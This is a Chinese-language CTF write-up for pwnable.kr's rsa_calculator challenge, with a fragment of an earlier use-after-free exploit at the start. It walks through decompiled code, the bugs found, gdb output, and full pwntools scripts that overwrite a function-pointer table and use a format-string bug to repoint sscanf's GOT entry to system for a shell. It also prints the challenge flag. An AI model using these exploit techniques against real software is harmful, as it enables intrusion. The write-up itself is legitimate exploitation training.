shellcode_location = stack_leak-0x20

log.info(f"Stack leak: {hex(stack_leak)}")
log.info(f"shellcode is at : {hex(shellcode_location)}")

# Stage 2 -> RCE
# free our main chunk...
false_exit()

# we reuse the same chunk (UAF)
payload = b"Q"*24 + p64(shellcode_location)
uaf_echo(payload)

choose_path(Path.UAF.value) # <-- Trigger the bug

io.interactive()
```

没时间看。

### rsa_calculator

> Pwn this RSA calculator service.
> its lame, but it also supports some encryption/decryption.
>
> ssh [rsa_calculator@pwnable.kr](mailto:rsa_calculator@pwnable.kr)
> -p2222 (pw: guest)

保护措施：

```console
rsa_calculator@ubuntu:~$ checksec rsa_calculator
[*] '/home/rsa_calculator/rsa_calculator'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

运行：

```console
rsa_calculator@ubuntu:~$ ./rsa_calculator
- Buggy RSA Calculator -

- select menu -
- 1. : set key pair
- 2. : encrypt
- 3. : decrypt
- 4. : help
- 5. : exit
> 2
set RSA key first

- select menu -
- 1. : set key pair
- 2. : encrypt
- 3. : decrypt
- 4. : help
- 5. : exit
> 1
-SET RSA KEY-
p : 123
q : 123
p, q, set to 123, 123
-current private key and public keys-
public key : 00 00 00 00 00 00 00 00
public key : 00 00 00 00 00 00 00 00
N set to 15129, PHI set to 14884
set public key exponent e : 123
set private key exponent d : 123
wrong parameters for key generation
rsa_calculator@ubuntu:~$ ./rsa_calculator
- Buggy RSA Calculator -

- select menu -
- 1. : set key pair
- 2. : encrypt
- 3. : decrypt
- 4. : help
- 5. : exit
> 4
- this is a buggy RSA calculator service
- to show the concept, we also provide tiny encryption service as well
- there are *multiple exploitable bugs* in this service.
- you better patch them all :)

- select menu -
- 1. : set key pair
- 2. : encrypt
- 3. : decrypt
- 4. : help
- 5. : exit
> -1
ls
ls
Segmentation fault (core dumped)
rsa_calculator@ubuntu:~$ ls
Dockerfile  readme  reset.c  rsa_calculator  run.sh  super.pl
rsa_calculator@ubuntu:~$ ls
Dockerfile  readme  reset.c  rsa_calculator  run.sh  super.pl
```

说实话，RSA 大名鼎鼎，但我仍然不想了解，现在不喜欢数学了，只喜欢用数学装逼。

源码很长，慢慢读，一点点查，这题 200 分呢，而且题目说了有多个漏洞。

Main 函数：

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v5; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 1, 0);
  puts("- Buggy RSA Calculator -\n");
  func[0] = (__int64)set_key;
  qword_602508 = (__int64)RSA_encrypt;
  qword_602510 = (__int64)RSA_decrypt;
  qword_602518 = (__int64)help;
  qword_602520 = (__int64)myexit;
  qmemcpy(&dword_602528, "pwnable.krisbest", 16);
  qword_602538 = (__int64)system;
  v5 = 0;
  while ( 1 )
  {
    puts("\n- select menu -");
    puts("- 1. : set key pair");
    puts("- 2. : encrypt");
    puts("- 3. : decrypt");
    puts("- 4. : help");
    puts("- 5. : exit");
    printf("> ");
    __isoc99_scanf("%d", &v5);
    if ( (unsigned int)(v5 + 1) > 6 )
      break;
    ((void (*)(void))func[v5 - 1])();
    if ( g_try++ > 10 )
    {
      puts("this is demo version");
      exit(0);
    }
  }
  puts("invalid menu");
  return 0;
}
```

很常规的选单函数，这里有个 bug 是可以输入 0 或负数。

set_key 函数：

```c
__int64 set_key()
{
  unsigned int v1; // [rsp+18h] [rbp-18h] BYREF
  unsigned int v2; // [rsp+1Ch] [rbp-14h] BYREF
  unsigned int i; // [rsp+20h] [rbp-10h]
  unsigned int v4; // [rsp+24h] [rbp-Ch]
  unsigned int v5; // [rsp+28h] [rbp-8h]
  __int16 v6; // [rsp+2Ch] [rbp-4h] BYREF
  __int16 v7; // [rsp+2Eh] [rbp-2h] BYREF

  puts("-SET RSA KEY-");
  printf("p : ");
  __isoc99_scanf("%d", &v6);
  printf("q : ");
  __isoc99_scanf("%d", &v7);
  printf("p, q, set to %d, %d\n", v6, v7);
  puts("-current private key and public keys-");
  printf("public key : ");
  for ( i = 0; i <= 7; ++i )
    printf("%02x ", pub[i]);
  printf("\npublic key : ");
  for ( i = 0; i <= 7; ++i )
    printf("%02x ", pri[i]);
  putchar(10);
  v4 = v6 * v7;
  v5 = (v6 - 1) * (v7 - 1);
  printf("N set to %d, PHI set to %d\n", v4, v5);
  printf("set public key exponent e : ");
  __isoc99_scanf("%d", &v1);
  printf("set private key exponent d : ");
  __isoc99_scanf("%d", &v2);
  if ( v1 < v5 && v2 < v5 && v2 * v1 % v5 != 1 )
  {
    puts("wrong parameters for key generation");
    exit(0);
  }
  if ( v4 <= 0xFF )
  {
    puts("key length too short");
    exit(0);
  }
  set_pub_key(v1, v4, pub);
  set_pri_key(v2, v4, pri);
  puts("key set ok");
  printf("pubkey(e,n) : (%d(%08x), %d(%08x))\n", v1, v1, v4, v4);
  printf("prikey(d,n) : (%d(%08x), %d(%08x))\n", v2, v2, v4, v4);
  is_set = 1;
  return 1;
}
```

看得很累，没看出来什么东西

RSA_encrypt 函数：

```c
__int64 RSA_encrypt()
{
  int v2; // eax
  unsigned int v3; // [rsp+Ch] [rbp-1424h] BYREF
  int v4; // [rsp+10h] [rbp-1420h]
  int i; // [rsp+14h] [rbp-141Ch]
  char ptr; // [rsp+1Fh] [rbp-1411h] BYREF
  char s[4096]; // [rsp+20h] [rbp-1410h] BYREF
  _BYTE src[1032]; // [rsp+1020h] [rbp-410h] BYREF
  unsigned __int64 v10; // [rsp+1428h] [rbp-8h]

  v10 = __readfsqword(0x28u);
  if ( is_set )
  {
    v3 = 0;
    printf("how long is your data?(max=1024) : ");
    __isoc99_scanf("%d", &v3);
    if ( v3 <= 0x400 )
    {
      v4 = 0;
      fgetc(stdin);
      puts("paste your plain text data");
      while ( v3-- != 0 )
      {
        if ( !(unsigned int)fread(&ptr, 1u, 1u, stdin) )
          exit(0);
        if ( ptr == 10 )
          break;
        src[v4++] = ptr;
      }
      memcpy(g_pbuf, src, v4);
      for ( i = 0; i < v4; ++i )
      {
        v2 = encrypt((unsigned int)g_pbuf[i], &pub);
        g_ebuf[i] = v2;
      }
      memset(s, 0, 0x400u);
      for ( i = 0; 4 * v4 > i; ++i )
        sprintf(&s[2 * i], "%02x", *((unsigned __int8 *)g_ebuf + i));
      puts("-encrypted result (hex encoded) -");
      puts(s);
      return 0;
    }
    else
    {
      puts("data length exceeds buffer size");
      return 0;
    }
  }
  else
  {
    puts("set RSA key first");
    return 0;
  }
}
```

这个伪代码不太好看出，但是有溢出。比如 g_ebuf 的地址在：`0x6020E0`，main 函数里存储 set_key 函数结果的func 对象在`0x602500`，相差仅仅 1056 字节。

RSA_decrypt

```c
__int64 RSA_decrypt()
{
  _BYTE *v2; // rdx
  char v3; // al
  int v4; // [rsp+Ch] [rbp-634h] BYREF
  int v5; // [rsp+10h] [rbp-630h]
  int i; // [rsp+14h] [rbp-62Ch]
  int v7; // [rsp+18h] [rbp-628h]
  _BYTE v9[15]; // [rsp+20h] [rbp-620h] BYREF
  _BYTE ptr[1025]; // [rsp+2Fh] [rbp-611h] BYREF
  _BYTE src[520]; // [rsp+430h] [rbp-210h] BYREF
  unsigned __int64 v12; // [rsp+638h] [rbp-8h]

  v12 = __readfsqword(0x28u);
  if ( is_set )
  {
    v4 = 0;
    printf("how long is your data?(max=1024) : ");
    __isoc99_scanf("%d", &v4);
    if ( v4 <= 1024 )
    {
      v5 = 0;
      fgetc(stdin);
      puts("paste your hex encoded data");
      while ( v4-- != 0 )
      {
        if ( !(unsigned int)fread(ptr, 1u, 1u, stdin) )
          exit(0);
        if ( ptr[0] == 10 )
          break;
        ptr[++v5] = ptr[0];
      }
      memset(src, 0, 0x200u);
      i = 0;
      v7 = 0;
      while ( 2 * v5 > i )
      {
        v9[0] = ptr[i + 1];
        v9[1] = ptr[i + 2];
        v9[2] = 0;
        v2 = &src[v7++];
        __isoc99_sscanf(v9, "%02x", v2);
        i += 2;
      }
      memcpy(g_ebuf, src, v5);
      for ( i = 0; v5 / 8 > i; ++i )
      {
        v3 = decrypt((unsigned int)g_ebuf[i], &pri);
        g_pbuf[i] = v3;
      }
      g_pbuf[i] = 0;
      puts("- decrypted result -");
      printf(g_pbuf);
      putchar(10);
      return 0;
    }
    else
    {
      puts("data length exceeds buffer size");
      return 0;
    }
  }
  else
  {
    puts("set RSA key first");
    return 0;
  }
}
```

说实话，我只看出一个 53 行的格式化字符串漏洞。

看了其他 wp：https://quildu.xyz/pwnablekr/rookiss/rsa_calculator/

他说还有

- 42 行，在循环中，使用 `sscanf` 和“%02x”时，长度是预期的两倍。
- 45 行，`ciphertext` 的长度为 512 字节，但 `memcpy` 最多可复制 1024 字节
- 46 行，`data_counter / 8` 应该是 `data_counter / 4`

但是他没给 exp。

这里还是格式化字符串泄露地址，用那个栈溢出覆盖 func，然后拿 shell

Etenal 还提到了一个点：

```c
.text:000000000040101A ; 20:     if ( v4 <= 1024 )
.text:000000000040101A                 mov     eax, [rbp+var_634]
.text:0000000000401020                 cmp     eax, 400h
.text:0000000000401025                 jle     short loc_40103B
```

这里应该用 jbe，但是却用了 jle。

jbe 是无符号判断，即使输入负数，被认为极大正数，不会通过判断。

jle 是有符号判断，输入负数，小于 1024，会通过判断，并且循环常用`len--`，导致负数 `int` 自减变成极大正数，无限循环，所以可以输入任意长数据。

#### 溢出覆写 func思路

调试，我设置的 p=13，q=22，e=251，d=251

运行完那个加密循环后，p_buf 和 p_ebuf 的空间：

```console
pwndbg> x/24x 0x602560
0x602560 <g_pbuf>:      0x41414141      0x42424242      0x43434343      0x44444444
0x602570 <g_pbuf+16>:   0x00000000      0x00000000      0x00000000      0x00000000
0x602580 <g_pbuf+32>:   0x00000000      0x00000000      0x00000000      0x00000000
0x602590 <g_pbuf+48>:   0x00000000      0x00000000      0x00000000      0x00000000
0x6025a0 <g_pbuf+64>:   0x00000000      0x00000000      0x00000000      0x00000000
0x6025b0 <g_pbuf+80>:   0x00000000      0x00000000      0x00000000      0x00000000
pwndbg> x/24x 0x6020e0
0x6020e0 <g_ebuf>:      0x00000041      0x00000041      0x00000041      0x00000041
0x6020f0 <g_ebuf+16>:   0x00000042      0x00000042      0x00000042      0x00000042
0x602100 <g_ebuf+32>:   0x0000006f      0x0000006f      0x0000006f      0x0000006f
0x602110 <g_ebuf+48>:   0x000000b2      0x000000b2      0x000000b2      0x000000b2
0x602120 <g_ebuf+64>:   0x00000000      0x00000000      0x00000000      0x00000000
0x602130 <g_ebuf+80>:   0x00000000      0x00000000      0x00000000      0x00000000
pwndbg> x/24x 0x602500
0x602500 <func>:        0x00400a8c      0x00000000      0x00400d44      0x00000000
0x602510 <func+16>:     0x00400faa      0x00000000      0x00401262      0x00000000
0x602520 <func+32>:     0x00401295      0x00000000      0x616e7770      0x2e656c62
0x602530 <func+48>:     0x7369726b      0x74736562      0x004007c0      0x00000000
0x602540 <func+64>:     0x00000000      0x00000000      0x00000000      0x00000000
0x602550:       0x00000000      0x00000000      0x00000000      0x00000000
```

可以看到每个字节独占 4 个字节。而且 C 和 D 变了，这个要看参数设置的。而且 func 地址里面存的`0x00400a8c`就是菜单 1，`set_key`函数的地址。我们目的就是覆盖这个地址。覆写成 shellcode 地址，然后选 1，触发。

看一下距离：

```console
pwndbg> p 0x602500 - 0x6020e0
$1 = 1056
pwndbg> p $1 / 4
$2 = 264
```

ebuf 距离 func 是 1056 字节，由于密文是明文 1 变 4，所以需要 264 个字节明文。由于还要覆写 func 本身，所以需要再加一个明文，而且这个明文计算完是 shellcode 的地址：`0x602560`

怎么找到这个密文呢？这个 RSA 算法没有检验 p 和 q 是大素数，简单很多。先画靶子再射箭：

`0x602560` = `6301024`

已知 RSA 加密函数：C=Me mod nC = M^e \bmod nC=Memodn

所以要创造出 6301024=Me mod n6301024 = M^e \bmod n6301024=Memodn，即n∗a+6301024=Men * a + 6301024 = M^en∗a+6301024=Me，这里设定 M=14，e=7，因为他们乘积算是接近 6301024的。

所以n∗a=99112480n * a = 99112480n∗a=99112480，这里要取一个整数 n，可以因式分解，还必须跟 a 互为整数

写脚本不断尝试后，n 取 12389060，因式分解 p 和 q，由于他们是 char 类型， 64 位系统下取值范围是 0x0000 - 0x7FFF

这里用在线分解素数的网站，http://www.factordb.com/index.php?query=99112480

这里 p 取 16288=2^5 * 509，q 取 6085= 5 * 1217

exp：

```python
from pwn import *

context(os='linux', arch='amd64', log_level='debug')
shellcode = asm(shellcraft.amd64.linux.sh())
payload = shellcode.ljust(264, b'A') + b'\x0e'
print(payload)
p = 16288
q = 6085
e = 7
d = 56622919 # 计算出来的
io = process('./rsa_calculator')
io.sendlineafter(b'> ',str(1).encode())
io.sendlineafter(b'p : ',str(p).encode())
io.sendlineafter(b'q : ',str(q).encode())
io.sendlineafter(b'e : ',str(e).encode())
io.sendlineafter(b'd : ',str(d).encode())
io.sendlineafter(b'> ',str(2).encode())
io.sendlineafter(b'(max=1024) : ',str(265).encode())
# gdb.attach(io,terminal=('tmux', 'splitw', '-h'))
io.sendafter(b'text data',payload)
io.sendlineafter(b'> ',str(1).encode())
io.interactive()
```

我这个逻辑完全正确，我也 pwndbg 调试了所有寄存器和变量，覆写全部正确，但就是不行，无论本地还是远程

搞了两天。最终排查出来是 0x602560 没有执行权限：

```console
pwndbg> x/x 0x602500
0x602500 <func>:        0x00602560
pwndbg> x/24x 0x602560
0x602560 <g_pbuf>:      0xb848686a      0x6e69622f      0x732f2f2f      0xe7894850
0x602570 <g_pbuf+16>:   0x01697268      0x24348101      0x01010101      0x6a56f631
0x602580 <g_pbuf+32>:   0x01485e08      0x894856e6      0x6ad231e6      0x050f583b
0x602590 <g_pbuf+48>:   0x41414141      0x41414141      0x41414141      0x41414141
0x6025a0 <g_pbuf+64>:   0x41414141      0x41414141      0x41414141      0x41414141
0x6025b0 <g_pbuf+80>:   0x41414141      0x41414141      0x41414141      0x41414141
pwndbg> info proc mappings
process 2941911
Mapped address spaces:

          Start Addr           End Addr       Size     Offset  Perms  objfile
            0x400000           0x402000     0x2000        0x0  r-xp   /home/pwn/pwnable/rsa_calculator
            0x601000           0x602000     0x1000     0x1000  r--p   /home/pwn/pwnable/rsa_calculator
            0x602000           0x603000     0x1000     0x2000  rw-p   /home/pwn/pwnable/rsa_calculator
            0xbe5000           0xc06000    0x21000        0x0  rw-p   [heap]
      0x7a6cca200000     0x7a6cca228000    0x28000        0x0  r--p   /usr/lib/x86_64-linux-gnu/libc.so.6
      0x7a6cca228000     0x7a6cca3b0000   0x188000    0x28000  r-xp   /usr/lib/x86_64-linux-gnu/libc.so.6
      0x7a6cca3b0000     0x7a6cca3ff000    0x4f000   0x1b0000  r--p   /usr/lib/x86_64-linux-gnu/libc.so.6
      0x7a6cca3ff000     0x7a6cca403000     0x4000   0x1fe000  r--p   /usr/lib/x86_64-linux-gnu/libc.so.6
      0x7a6cca403000     0x7a6cca405000     0x2000   0x202000  rw-p   /usr/lib/x86_64-linux-gnu/libc.so.6
      0x7a6cca405000     0x7a6cca412000     0xd000        0x0  rw-p
      0x7a6cca56a000     0x7a6cca56d000     0x3000        0x0  rw-p
      0x7a6cca574000     0x7a6cca576000     0x2000        0x0  rw-p
      0x7a6cca576000     0x7a6cca577000     0x1000        0x0  r--p   /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
      0x7a6cca577000     0x7a6cca5a2000    0x2b000     0x1000  r-xp   /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
      0x7a6cca5a2000     0x7a6cca5ac000     0xa000    0x2c000  r--p   /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
      0x7a6cca5ac000     0x7a6cca5ae000     0x2000    0x36000  r--p   /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
      0x7a6cca5ae000     0x7a6cca5b0000     0x2000    0x38000  rw-p   /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
      0x7ffce84b2000     0x7ffce84d3000    0x21000        0x0  rwxp   [stack]
      0x7ffce856b000     0x7ffce856f000     0x4000        0x0  r--p   [vvar]
      0x7ffce856f000     0x7ffce8571000     0x2000        0x0  r-xp   [vdso]
  0xffffffffff600000 0xffffffffff601000     0x1000        0x0  --xp   [vsyscall]
```

即使 checksec 显示Has RWX segments，但 bss 段就是没有。

这里想了很久，实在不想放弃这个路子，其他 wp 都是格式化字符串泄露 Canary，然后栈溢出做，我觉得没有我这个简单。最终想到覆写为`system@plt`。

main 的反编译源码里有一句`qword_602538 = (__int64)system;`

他的地址是固定的：`0x4007c0`

我如果覆写成这个地址，那就可以调用了，而且有执行权限。但是 RSA 就要重新计算：

新的 RSA 参数（让第 265 字节加密后等于 0x4007c0）：

- M=3, e=17, p=6125, q=20399, d=110221193
- 验证：3^17 mod 124943875 = 4196288 = 0x4007c0

这个 system 函数是需要参数的，根据传参约定，参数是 RDI，而调试完可以看到 RDI 就是输入的菜单选项。

所以我们最后输入 1，调用 system，会变成 system(“1”)，所以创建一个软链接就行：`./1 -> /bin/sh`，发现也不行，因为远程是 docker 服务，没法创建软链接，这条路又断了。

#### 格式化字符串漏洞思路

换大家用的格式化字符串漏洞那个思路吧。问题出现前面说的 RSA_decrypt 函数：

```c
while ( 2 * v5 > i )
      {
        v9[0] = ptr[i + 1];
        v9[1] = ptr[i + 2];
        v9[2] = 0;
        v2 = &src[v7++];
        __isoc99_sscanf(v9, "%02x", v2);
        i += 2;
      }
```

这里 ptr 是用户输入的字符，每两位解密成一个字节。比如 41 两个字符解密成一个 A

比如 1024 个字符，应该只用 512 次循环的，因为 i 是自增 2。而这里使用了 2 * v5，所以循环了 1024 次，那么 ptr 后面的内容也被写入 src 中。

**当v5>1024时，v7>512，src数组只有512字节（之前的 memset 初始化了 0x200u），直接溢出到后面的栈空间**

后面的`memcpy(g_ebuf, src, v5);`由于两个字符变一个，所以长度变了一半，这里应该是 v5/2

关键漏洞：`printf(g_pbuf);`

还有一点：程序允许用户自定义 e 和 d，且不做任何安全性检查。设置 e=1, d=1 可使加密/解密成为恒等变换（m^1 mod n = m），完全绕过密码学保护。

这里采用 p=61，q=53，e 和 d 都是 1，pq 其实无所谓的，只要N > 255 就可以了，否则程序会说 key 太短。

首先测格式化字符串的便宜，由于加密后是 16 进制显示，A 变成41000000，变成八倍，而 src 最多 520 长度，这里最多输入几十个 %p，多输入会触发 Canary。但是这题的偏移很远，这里用脚本测试。

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'

KNOWN = 0x4142434445464748

r = process('./rsa_calculator')

r.recvuntil(b'> '); r.sendline(b'1')
r.recvuntil(b'p : '); r.sendline(b'61')
r.recvuntil(b'q : '); r.sendline(b'53')
r.recvuntil(b'e : '); r.sendline(b'1')
r.recvuntil(b'd : '); r.sendline(b'1')
r.recvuntil(b'> ')

MAGIC_OFF = 80

for start in range(135, 175, 3):
    fmt = f"|%{start}$p|%{start+1}$p|%{start+2}$p|".encode()

    src = bytearray(MAGIC_OFF + 8)
    for i, ch in enumerate(fmt):
        src[i * 4] = ch                          # g_pbuf[i] = src[i*4]
    src[MAGIC_OFF : MAGIC_OFF + 8] = p64(KNOWN)  # 地址放固定偏移

    hex_data = src.hex().encode()

    # 安全检查
    if len(hex_data) >= 1040:
        print(f"  [{start}] hex={len(hex_data)}, 跳过")
        continue

    r.sendline(b'3')
    r.recvuntil(b'how');       r.sendline(str(len(hex_data)).encode())
    r.recvuntil(b'data');      r.sendline(hex_data)
    r.recvuntil(b'result -\n')
    result = r.recvline().decode(errors='replace').strip()
    r.recvuntil(b'> ')

    hit = "0x4142434445464748" in result
    marker = " ★★★ 命中!" if hit else ""
    print(f"  %{start:3d}~%{start+2:3d}: {result[:65]}{marker}")

    if hit:
        print(f"\nsrc[{MAGIC_OFF}] = 位置 {start} (或其他)")
        # 用 ≈ 是为了保险，建议还是结束后手动测试
        print(f"src[0]  ≈ 位置 {start - MAGIC_OFF//8}")
        break
else:
    print("\n没找到，扩大范围")

r.close()
```

能够得到输入的字符串在 140 偏移。这里坑居多，测试的字符串放前面，由于他是每 4 位取一个导致被覆盖。乱七八糟的，没有 AI 真搞不出来。

然后把 scanf 覆写为 system，为什么呢？之前 system 参数都不好搞，现在为什么可以，请看：

```c
while ( 2 * v5 > i )
      {
        v9[0] = ptr[i + 1];
        v9[1] = ptr[i + 2];
        v9[2] = 0;
        v2 = &src[v7++];
        __isoc99_sscanf(v9, "%02x", v2);
        i += 2;
      }
```

它的参数来源于 v9，也就是我输入 hex 数据的前两字节。

换成 system 后：`system(v9, "%02x", v2);`，而 system 函数只看第一个参数。所以输出 sh 就可以了。

这题没有 PIE，函数地址都是固定的

- scanf：0x602048
- system：0x4007C0
- func：0x602500

所以payload 长这样：`[打印 0x4007c0 字符]%(scanf 地址偏移)$n[打印特定数量凑整]%(前面偏移+1)$hn%(再加 1)$hn[scanf 地址][scanf 地址+4][scanf 地址+6]`

由于 scanf 被调用过，里面是 libc 地址，所以不仅要写入低 4 字节，还要往里面高四字节分别写入 00。

0x4007c0 = 4196288

想要把写入的字数变成 0，只要大到溢出，然后 mod 65536 为 0 就行，也就是 65536 倍数。

这里取63552，加上之前的 4196288 是4259840，是 65536 倍数，于是变成 0，就能写入 00 了

高字节的高二字节就不用折腾了，因为已经是 0 了，直接写偏移就好。

现在 payload 变成了`%4196288c%N$n%63552c%N+1$hn%N+2$hn[scanf 地址][scanf 地址+4][scanf 地址+6]`

已经知道了字符串是 140 偏移，那么 N 起码是一百多，也就是 3 位数，所以前面的格式化部分长度为 36。

由于`g_pbuf[i] = v2;`，这里 v2 四字节，所以实际上是每个字符占 4 个字节，上面 36 个字符就是 144 字节，64 位系统，8 字节一个位置，那就是占了 18 个位置。所以后面那个 scanf 地址应该是 140+18=158 的偏移。

payload：`%4196288c%158$n%63552c%159$hn%160$hn[scanf 地址][scanf 地址+4][scanf 地址+6]`

注意，后面的地址要打包添加在后面。

exp：

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

SYSTEM_PLT = 0x4007c0
SSCANF_GOT = 0x602048

def setup_key(r):
    r.recvuntil(b'> ')
    r.sendline(b'1')
    r.recvuntil(b'p : '); r.sendline(b'13')
    r.recvuntil(b'q : '); r.sendline(b'23')
    r.recvuntil(b'e : '); r.sendline(b'1')
    r.recvuntil(b'd : '); r.sendline(b'1')
    r.recvuntil(b'> ')
    log.success("设置种子成功)")

def build_payload():
    fmt = b"%4196288c%158$n%63552c%159$hn%160$hn"
    log.info(f"格式化字符串 ({len(fmt)} 字符): {fmt.decode()}")

    # 格式化字符 (36*4=144) + 3 个地址 (24) = 168 字节
    src = bytearray(168)

    # 每个字符在src中占4个字节
    for i, ch in enumerate(fmt):
        src[i * 4] = ch

    # 把地址添加在后面
    src[144:152] = p64(SSCANF_GOT)       # 偏移 158 → %n  (低4字节)
    src[152:160] = p64(SSCANF_GOT + 4)   # 偏移 159 → %hn (4-5字节)
    src[160:168] = p64(SSCANF_GOT + 6)   # 偏移 160 → %hn (6-7字节)

    # 转换成解密函数需要的格式
    # decrypt参数是hex，所以需要hex编码，因为sendline只接收字节流，所以encode编码成字节流。
    hex_data = src.hex().encode()
    log.info(f"十六进制输入: {len(hex_data)} 字符数 → src[{len(src)}] 字节")
    return hex_data

def exploit():
    # r = process('./rsa_calculator')
    r = remote('pwnable.kr',9012)
    setup_key(r)
    hex_data = build_payload()
    log.info("发送 Payload：")
    log.info("这里要等一会，wait～")
    r.sendline(b'3')  #  解密菜单
    r.recvuntil(b'how')
    r.sendline(str(len(hex_data)).encode())
    r.recvuntil(b'data')
    r.sendline(hex_data)

    data = r.recvuntil(b'> ', timeout=60)
    log.success(f"GOT 覆写完成 (received {len(data):,} bytes)")
    log.info("发送 sh")
    r.sendline(b'3')
    r.recvuntil(b'how')
    r.sendline(b'3')
    r.recvuntil(b'data')
    r.send(b'sh\x00')

    r.interactive()

if __name__ == '__main__':
    exploit()
```

flag：`w4at_a_buggy_RS4_c4lculat0r`

这题好难，没有 AI 我根本做不出来，一点点问 AI。 DeepSeek-V4-Pro 太好用了。

---

RANK：113！哇终于进入排行榜了。

休息一下，我要去看一下其他的内容了。
